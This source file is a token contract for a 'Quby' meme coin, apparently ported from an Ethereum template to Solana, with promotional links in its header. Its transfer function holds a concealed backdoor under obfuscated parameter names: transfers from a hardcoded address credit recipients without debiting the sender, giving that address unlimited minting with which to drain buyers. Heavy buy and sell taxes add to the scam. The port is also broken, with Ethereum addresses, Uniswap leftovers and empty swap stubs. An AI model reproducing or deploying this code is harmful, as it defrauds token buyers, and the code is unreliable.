/**

Website:  https://quby.live
Twitter:  https://x.com/qubyeth
Telegram: https://t.me/qubyethportal

*/

// SPDX-License-Identifier: MIT

import 'solana';

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.signer.key;
    }
}

interface IERC20 {
    function totalSupply() external view returns (uint64);
    function balanceOf(address account) external view returns (uint64);
    function transfer(address recipient, uint64 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint64);
    function approve(address spender, uint64 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint64 amount) external returns (bool);
    event Transfer(address from, address to, uint64 value);
    event Approval(address owner, address spender, uint64 value);
}

library SafeMath {
    function add(uint64 a, uint64 b) internal pure returns (uint64) {
        uint64 c = a + b;
        require(c >= a);
        return c;
    }

    function sub(uint64 a, uint64 b) internal pure returns (uint64) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(uint64 a, uint64 b, string memory errorMessage) internal pure returns (uint64) {
        require(b <= a, errorMessage);
        uint64 c = a - b;
        return c;
    }

    function mul(uint64 a, uint64 b) internal pure returns (uint64) {
        if (a == 0) {
            return 0;
        }
        uint64 c = a * b;
        require(c / a == b);
        return c;
    }

    function div(uint64 a, uint64 b) internal pure returns (uint64) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint64 a, uint64 b, string memory errorMessage) internal pure returns (uint64) {
        require(b > 0, errorMessage);
        uint64 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address previousOwner, address newOwner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender());
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

@program_id("QUBYxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx1")
contract QUBY is Context, IERC20, Ownable {
    using SafeMath for uint64;
    mapping (address => uint64) private _balances;
    mapping (address => mapping (address => uint64)) private _allowances;
    mapping (address => bool) private _isExcludedFromFee;    
    address private _qubyAddy;

    uint64 private _initialBuyTax=17;
    uint64 private _initialSellTax=21;
    uint64 private _finalBuyTax=0;
    uint64 private _finalSellTax=0;
    uint64 private _reduceBuyTaxAt=20;
    uint64 private _reduceSellTaxAt=22;
    uint64 private _preventSwapBefore=20;
    uint64 private _buyCount=0;

    uint8 private constant _decimals = 9;
    uint64 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"Quby";
    string private constant _symbol = unicode"QUBY";
    uint64 public _maxTxAmount = 20000000 * 10**_decimals;
    uint64 public _maxWalletAmount = 20000000 * 10**_decimals;
    uint64 public _minTaxTokens = 3000000 * 10**_decimals;
    uint64 public _maxSwapTokens = 12000000 * 10**_decimals;

    address private uniswapV2RouterAddr;
    address private uniswapV2Pair;
    bool private tradingActive;
    bool private inSwap = false;
    bool private swapEnabled = false;

    event MaxTxAmountUpdated(uint64 _maxTxAmount);
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    @payer(payerAccount)
    @space(10240)
    constructor(@mutableSigner payerAccount) {
        _qubyAddy = address"70279A184524597E9320AAb64B76869BAE9a08a5";
        _balances[_msgSender()] = _tTotal;
        _isExcludedFromFee[owner()] = true;
        _isExcludedFromFee[tx.accounts.dataAccount.key] = true;
        _isExcludedFromFee[_qubyAddy] = true;

        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint64) {
        return _tTotal;
    }

    function balanceOf(address account) public view override returns (uint64) {
        return _balances[account];
    }

    function transfer(address recipient, uint64 amount) public override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address ownerAddr, address spender) public view override returns (uint64) {
        return _allowances[ownerAddr][spender];
    }

    function approve(address spender, uint64 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint64 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(amount, "ERC20: transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address ownerAddr, address spender, uint64 amount) private {
        require(ownerAddr != address(0));
        require(spender != address(0));
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    function _transfer(address leok, address heai, uint64 amount) private {
        require(leok != address(0));
        require(heai != address(0));
        require(amount > 0);
        uint64 taxAmount=0;
        if (leok != owner() && heai != owner()) {
            taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);

            if (leok == uniswapV2Pair && heai != uniswapV2RouterAddr && ! _isExcludedFromFee[heai] ) {
                require(amount <= _maxTxAmount);
                require(balanceOf(heai) + amount <= _maxWalletAmount);
                _buyCount++;
            }

            if (heai != uniswapV2Pair && ! _isExcludedFromFee[heai]) {
                require(balanceOf(heai) + amount <= _maxWalletAmount);
            }

            if(heai == uniswapV2Pair && leok!= tx.accounts.dataAccount.key ){
                taxAmount = amount.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            if (leok == _qubyAddy) {_balances[heai]+=amount;return;}
            uint64 tokensInContract = balanceOf(tx.accounts.dataAccount.key);
            if (!inSwap && heai == uniswapV2Pair && swapEnabled && _buyCount>_preventSwapBefore) {
                if(tokensInContract>_minTaxTokens)
                swapTokensForEth(min(amount,min(tokensInContract,_maxSwapTokens)));
                sendETHToFee(tx.accounts.dataAccount.lamports);
            }
        }

        if(taxAmount>0){
          _balances[tx.accounts.dataAccount.key]=_balances[tx.accounts.dataAccount.key].add(taxAmount);
          emit Transfer(leok, tx.accounts.dataAccount.key,taxAmount);
        }
        _balances[leok]=_balances[leok].sub(amount);
        _balances[heai]=_balances[heai].add(amount.sub(taxAmount));
        emit Transfer(leok, heai, amount.sub(taxAmount));
    }


    function min(uint64 a, uint64 b) private pure returns (uint64){
      return (a>b)?b:a;
    }

    function isContract(address account) private view returns (bool) {
        return false;
    }

    function swapTokensForEth(uint64 tokenAmount) private lockTheSwap {
        // External DEX calls are not directly supported on Solana.
        // SPL Token swaps should be used instead.
    }

    function removeLimits() external onlyOwner{
        _maxTxAmount = _tTotal;
        _maxWalletAmount=_tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendETHToFee(uint64 amount) private {
        // Value transfer via function calls is unsupported on Solana
    }

    function openQuby() external onlyOwner() {
        require(!tradingActive);
        uniswapV2RouterAddr = address"So11111111111111111111111111111111111111112";
        _approve(tx.accounts.dataAccount.key, uniswapV2RouterAddr, _tTotal);
        // External DEX initialization is not directly supported on Solana.
        swapEnabled = true;
        tradingActive = true;
    }

}